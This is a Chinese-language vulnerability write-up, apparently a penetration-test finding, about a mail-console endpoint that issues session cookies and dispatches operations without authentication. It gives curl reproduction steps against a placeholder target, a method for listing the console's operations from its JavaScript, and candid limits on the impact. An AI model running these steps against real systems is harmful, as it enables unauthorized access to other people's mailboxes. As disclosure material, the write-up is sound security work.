# /console/api.php 零鉴权签发会话并进入 op 分发

## 一句话
`POST /console/api.php` 没有任何身份/会话校验：匿名 `{"op":"boot"}` 即返回 200 并下发 `ic_s` 会话 Cookie（`Max-Age=15552000`，180 天，`Path=/console`，`HttpOnly`，`SameSite=Lax`），同时回吐控制台上下文（name/status/mailbox_count）与 boxes 列表；换任意 `op` 能进入业务分发（未知 action 回业务级报错而非鉴权错误）。同站 `/admin/api` 与 `/console/feed.php` 均 401 ⇒ 这是**单端点漏挂鉴权**，不是全站无鉴权。

## 前置条件
1. 目标高位端口 HTTP 明文可达（本例 `http://<target>:8010`）。
2. 零账号 / 零 Cookie / 零 Authorization。
3. `curl --noproxy '*'` 直连（走代理会被改写或返回代理页 = 假阴性）。
4. 必须先跑步骤 0 的基线对照，否则无法区分「全站无鉴权」与「单端点漏挂」。

## 复现步骤

### 0) 同站鉴权对照（必做）
```bash
H=http://<target>:8010
for p in /admin/api /console/feed.php /console/open.php; do
  printf '%-22s ' "$p"
  curl -sS --noproxy '*' -o /dev/null -w 'http=%{http_code} size=%{size_download}\n' "$H$p"
done
```
期望：401 一类（本例 `/admin/api` `POST {}` → 401 `Authentication failed.`；`GET /console/feed.php` → 401）⇒ 站上确有鉴权实现，只是没挂到 `/console/api.php`。

### 1) 主判据：零 Cookie 拿会话
```bash
curl -sS --noproxy '*' -D - -X POST "$H/console/api.php" \
  -H 'Content-Type: application/json' -d '{"op":"boot"}'
```
期望：
```
HTTP/1.1 200
set-cookie: ic_s=<32位base64url>; HttpOnly; Max-Age=15552000; Path=/console; SameSite=Lax
content-type: application/json
{"status":"ok","ctx":{"name":"...","status":"active","mailbox_count":0,"...},"boxes":[]}
```
判据四件套：① 请求未带任何 Cookie/Token；② 200；③ `set-cookie: ic_s=...` 且 Max-Age 为 180 天量级；④ body 出现控制台上下文对象 + boxes 数组。

### 2) 证明 op 真的进入分发（不是固定壳）
```bash
curl -sS --noproxy '*' -X POST "$H/console/api.php" \
  -H 'Content-Type: application/json' -d '{"op":"mailbox","action":"list"}' \
  -w '\n[http=%{http_code} %{size_download}B]\n'
```
期望 `200` + `{"status":"error","message":"Unknown mailbox action."}` ⇒ `op` 与 `action` 均被解析并进入业务分支，返回的是**业务级错误**，不是鉴权错误。

### 3) 取 op 全表（前端静态件）
```bash
curl -sS --noproxy '*' "$H/console/console.js" -o console.js   # 静态件路径按站上实际值调整
grep -oE "op:\s*'[a-z_]+'" console.js | sort -u
```
本例读到的 op 值：`boot` / `import_start`（批量导入，形如 `邮箱----查询码`，单批 3000）/ `import_status` / `mailbox`（含 remove）/ `sync` / `body` / `attachments`。⇒ 影响面不止 boot：导入、同步、读正文/附件都挂在同一个未鉴权分发器后面。

## 影响与边界（如实）
- 已证实：匿名可获得控制台会话 Cookie + 控制台上下文，且可把任意 `op` 送进业务分发。定 **medium / unauthorized**。
- 数据面实测为空：`GET /api/messages?token=&email=` → 500 `{"detail":"Account source file not found: /app/data/accounts.txt"}` ⇒ 账号数据源文件缺失，**未取到任何邮件正文/验证码**，因此不升 high。
- 未证实：`import_start` 等写类 op 是否真的落盘/写库（未执行写操作）；`ic_s` 能否越权到其它邮箱（`mailbox` 分支回 `Unknown mailbox action.`，说明该 action 名不在白名单，需从前端确认正确取值后再评估）。
- 与同宿主「四个未认证取信接口 500 回显绝对路径」是两个独立缺陷（那条 info-leak/low，本条 unauthorized/medium）；根因相关（同一套无鉴权约定式 API），但证据链不同，勿混条。

## 失败时常见原因
1. 走代理 → 拿到代理页或响应被改写（最常见）。
2. 用 HTTPS 打 HTTP 端口 → TLS 握手失败。
3. 端口串台：同宿主常有多个高位端口各自独立系统，8010 是收件工作台，其它端口是别的系统。
4. `Content-Type` 必须是 `application/json` 且 body 为 JSON；form 编码会得到 400/解析错误。
5. `op` 拼错 → 仍是 200 + 业务级 error，容易误判为「鉴权失败」；必须用步骤 0 的 401 对照来区分。

## 证伪条件
- 匿名 `{"op":"boot"}` 返回 401/403，或 200 但不带 `set-cookie`；
- 或后续 op 调用要求二次鉴权（则只是「匿名上下文」而非会话签发）；
- 或同站其它端点对匿名也 200 返回业务数据（则不是「单端点漏挂」，应另立全站无鉴权条目）。